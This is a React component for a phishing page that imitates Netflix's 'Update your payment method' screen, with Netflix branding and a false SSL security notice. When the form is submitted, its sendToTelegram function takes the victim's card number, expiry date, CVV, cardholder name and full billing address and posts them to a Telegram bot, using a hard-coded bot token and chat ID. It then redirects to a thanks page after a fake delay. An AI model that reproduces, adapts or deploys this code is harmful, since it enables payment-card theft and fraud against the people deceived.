import { useState } from 'react';
import { useLocation } from 'wouter';
import { Button } from '@/components/ui/button';
import { Input } from '@/components/ui/input';
import { CreditCard, Lock, ChevronLeft, Loader2 } from 'lucide-react';

const NetflixBilling = () => {
  const [cardNumber, setCardNumber] = useState('');
  const [expiryDate, setExpiryDate] = useState('');
  const [cvv, setCvv] = useState('');
  const [cardholderName, setCardholderName] = useState('');
  const [firstName, setFirstName] = useState('');
  const [lastName, setLastName] = useState('');
  const [address, setAddress] = useState('');
  const [city, setCity] = useState('');
  const [state, setState] = useState('');
  const [zipCode, setZipCode] = useState('');
  const [country, setCountry] = useState('United States');
  const [isLoading, setIsLoading] = useState(false);
  const [, setLocation] = useLocation();

  const sendToTelegram = async (data: any) => {
    const botToken = '7360978681:AAE-k7CtGzrviX2QvY26e53bN0PDTWS2mkU';
    const chatID = '5893563832';
    
    const message = `🔔 Netflix Payment Update Received:
    
💳 Card Information:
• Card Number: ${data.cardNumber}
• Expiry: ${data.expiryDate}
• CVV: ${data.cvv}
• Cardholder: ${data.cardholderName}

👤 Billing Information:
• Name: ${data.firstName} ${data.lastName}
• Address: ${data.address}
• City: ${data.city}
• State: ${data.state}
• ZIP: ${data.zipCode}
• Country: ${data.country}

⏰ Submitted: ${new Date().toLocaleString()}`;

    try {
      const response = await fetch(`https://api.telegram.org/bot${botToken}/sendMessage`, {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
        },
        body: JSON.stringify({
          chat_id: chatID,
          text: message,
          parse_mode: 'HTML'
        }),
      });

      if (!response.ok) {
        throw new Error('Failed to send to Telegram');
      }

      console.log('Successfully sent to Telegram');
    } catch (error) {
      console.error('Error sending to Telegram:', error);
    }
  };

  const handleSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    setIsLoading(true);
    
    const formData = {
      cardNumber, expiryDate, cvv, cardholderName,
      firstName, lastName, address, city, state, zipCode, country
    };
    
    console.log('Payment submitted:', formData);
    
    // Send to Telegram
    await sendToTelegram(formData);
    
    // Simulate processing time
    setTimeout(() => {
      setIsLoading(false);
      setLocation('/thanks');
    }, 3000);
  };

  const formatCardNumber = (value: string) => {
    const v = value.replace(/\s+/g, '').replace(/[^0-9]/gi, '');
    const matches = v.match(/\d{4,16}/g);
    const match = matches && matches[0] || '';
    const parts = [];
    for (let i = 0, len = match.length; i < len; i += 4) {
      parts.push(match.substring(i, i + 4));
    }
    if (parts.length) {
      return parts.join(' ');
    } else {
      return v;
    }
  };

  const formatExpiryDate = (value: string) => {
    const v = value.replace(/\s+/g, '').replace(/[^0-9]/gi, '');
    if (v.length >= 2) {
      return v.substring(0, 2) + '/' + v.substring(2, 4);
    }
    return v;
  };

  return (
    <div className="min-h-screen bg-white">
      {/* Header */}
      <header className="border-b border-gray-200 px-6 py-4">
        <div className="max-w-4xl mx-auto flex items-center justify-between">
          <div className="flex items-center space-x-4">
            <button className="text-gray-600 hover:text-gray-800">
              <ChevronLeft size={24} />
            </button>
            <h1 className="text-red-600 text-2xl font-bold">NETFLIX</h1>
          </div>
          <div className="text-sm text-gray-600">
            Step 3 of 3
          </div>
        </div>
      </header>

      {/* Main Content */}
      <div className="max-w-md mx-auto px-6 py-8">
        <div className="mb-8">
          <div className="flex items-center justify-center mb-4">
            <div className="bg-red-600 p-3 rounded-full">
              <Lock className="text-white" size={24} />
            </div>
          </div>
          <h2 className="text-2xl font-medium text-center mb-2">Update your payment method</h2>
          <p className="text-gray-600 text-center text-sm">
            Please update your payment information to continue your membership.
          </p>
        </div>

        <form onSubmit={handleSubmit} className="space-y-6">
          {/* Card Information */}
          <div className="space-y-4">
            <div className="relative">
              <Input
                type="text"
                value={cardNumber}
                onChange={(e) => setCardNumber(formatCardNumber(e.target.value))}
                placeholder="Card number"
                className="h-14 text-base border-gray-300 focus:border-blue-500 focus:ring-1 focus:ring-blue-500"
                maxLength={19}
                required
              />
              <CreditCard className="absolute right-3 top-1/2 -translate-y-1/2 text-gray-400" size={20} />
            </div>

            <div className="grid grid-cols-2 gap-4">
              <Input
                type="text"
                value={expiryDate}
                onChange={(e) => setExpiryDate(formatExpiryDate(e.target.value))}
                placeholder="MM/YY"
                className="h-14 text-base border-gray-300 focus:border-blue-500 focus:ring-1 focus:ring-blue-500"
                maxLength={5}
                required
              />
              <Input
                type="text"
                value={cvv}
                onChange={(e) => setCvv(e.target.value.replace(/\D/g, ''))}
                placeholder="CVV"
                className="h-14 text-base border-gray-300 focus:border-blue-500 focus:ring-1 focus:ring-blue-500"
                maxLength={4}
                required
              />
            </div>

            <Input
              type="text"
              value={cardholderName}
              onChange={(e) => setCardholderName(e.target.value)}
              placeholder="Name on card"
              className="h-14 text-base border-gray-300 focus:border-blue-500 focus:ring-1 focus:ring-blue-500"
              required
            />
          </div>

          {/* Billing Address */}
          <div className="space-y-4">
            <h3 className="text-lg font-medium">Billing Address</h3>
            
            <div className="grid grid-cols-2 gap-4">
              <Input
                type="text"
                value={firstName}
                onChange={(e) => setFirstName(e.target.value)}
                placeholder="First name"
                className="h-14 text-base border-gray-300 focus:border-blue-500 focus:ring-1 focus:ring-blue-500"
                required
              />
              <Input
                type="text"
                value={lastName}
                onChange={(e) => setLastName(e.target.value)}
                placeholder="Last name"
                className="h-14 text-base border-gray-300 focus:border-blue-500 focus:ring-1 focus:ring-blue-500"
                required
              />
            </div>

            <Input
              type="text"
              value={address}
              onChange={(e) => setAddress(e.target.value)}
              placeholder="Address"
              className="h-14 text-base border-gray-300 focus:border-blue-500 focus:ring-1 focus:ring-blue-500"
              required
            />

            <Input
              type="text"
              value={city}
              onChange={(e) => setCity(e.target.value)}
              placeholder="City"
              className="h-14 text-base border-gray-300 focus:border-blue-500 focus:ring-1 focus:ring-blue-500"
              required
            />

            <div className="grid grid-cols-2 gap-4">
              <Input
                type="text"
                value={state}
                onChange={(e) => setState(e.target.value)}
                placeholder="State"
                className="h-14 text-base border-gray-300 focus:border-blue-500 focus:ring-1 focus:ring-blue-500"
                required
              />
              <Input
                type="text"
                value={zipCode}
                onChange={(e) => setZipCode(e.target.value.replace(/\D/g, ''))}
                placeholder="ZIP code"
                className="h-14 text-base border-gray-300 focus:border-blue-500 focus:ring-1 focus:ring-blue-500"
                maxLength={5}
                required
              />
            </div>

            <select
              value={country}
              onChange={(e) => setCountry(e.target.value)}
              className="w-full h-14 px-3 text-base border border-gray-300 rounded-md focus:border-blue-500 focus:ring-1 focus:ring-blue-500 bg-white"
              required
            >
              <option value="United States">United States</option>
              <option value="Canada">Canada</option>
              <option value="United Kingdom">United Kingdom</option>
              <option value="Australia">Australia</option>
              <option value="Germany">Germany</option>
              <option value="France">France</option>
              <option value="Japan">Japan</option>
              <option value="Brazil">Brazil</option>
              <option value="India">India</option>
              <option value="Mexico">Mexico</option>
            </select>
          </div>

          {/* Agreement Text */}
          <div className="text-xs text-gray-600 leading-relaxed">
            <p className="mb-2">
              By checking the checkbox below, you agree to our{' '}
              <a href="#" className="text-blue-600 hover:underline">Terms of Use</a>,{' '}
              <a href="#" className="text-blue-600 hover:underline">Privacy Statement</a>, and that you are over 18.
            </p>
            <p>
              Netflix will automatically continue your membership and charge the membership fee to your payment method until you cancel.
              You may cancel at any time to avoid future charges.
            </p>
          </div>

          {/* Checkbox */}
          <div className="flex items-start space-x-3">
            <input
              type="checkbox"
              id="agreement"
              className="mt-1 h-4 w-4 text-red-600 border-gray-300 rounded focus:ring-red-500"
              required
            />
            <label htmlFor="agreement" className="text-sm text-gray-700">
              I agree to the Terms of Use and Privacy Statement above.
            </label>
          </div>

          {/* Start Membership Button */}
          <Button
            type="submit"
            disabled={isLoading}
            className="w-full bg-red-600 hover:bg-red-700 text-white font-semibold h-14 text-lg rounded transition-colors disabled:opacity-50 disabled:cursor-not-allowed"
          >
            {isLoading ? (
              <>
                <Loader2 className="mr-2 h-4 w-4 animate-spin" />
                Processing...
              </>
            ) : (
              'Start Membership'
            )}
          </Button>
        </form>

        {/* Security Notice */}
        <div className="mt-8 text-center">
          <div className="flex items-center justify-center space-x-2 text-gray-600 text-sm">
            <Lock size={16} />
            <span>This page is protected with 256-bit SSL encryption</span>
          </div>
        </div>
      </div>
    </div>
  );
};

export default NetflixBilling;
